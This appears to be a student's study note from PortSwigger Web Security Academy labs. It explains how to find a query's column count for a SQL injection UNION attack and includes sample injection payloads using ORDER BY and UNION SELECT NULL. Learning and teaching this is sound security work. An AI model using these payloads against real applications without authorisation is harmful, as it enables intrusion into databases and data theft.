# Determining the Number of Columns in SQL Injection

## 1. Introduction

A UNION attack requires both SELECT statements to return the same number of columns.

Therefore, the first step is to identify how many columns the original SQL query returns.

## 2. Method 1: ORDER BY

The `ORDER BY` method helps identify the number of columns.

Example:

```sql
' ORDER BY 1--
```

```sql
' ORDER BY 2--
```

```sql
' ORDER BY 3--
```

Increase the number until the application returns an error.

If `ORDER BY 3` works but `ORDER BY 4` produces an error, the original query likely has three columns.

## 3. Method 2: UNION SELECT NULL

Another method is to add NULL values one by one.

Example:

```sql
' UNION SELECT NULL--
```

```sql
' UNION SELECT NULL,NULL--
```

```sql
' UNION SELECT NULL,NULL,NULL--
```

When the query works without a column-count error, the correct number of columns has been identified.

## 4. Why Use NULL?

NULL is useful because it is compatible with many SQL data types.

This makes it a convenient value for testing UNION queries.

## 5. Practical Learning

During my PortSwigger SQL Injection lab, I tested different numbers of NULL values to identify the required column count.

I identified a query with three columns.

## 6. What I Learned

The number of columns in both SELECT statements must match for a UNION attack to work.

**Platform:** PortSwigger Web Security Academy  
**Topic:** Web Security  
**Category:** SQL Injection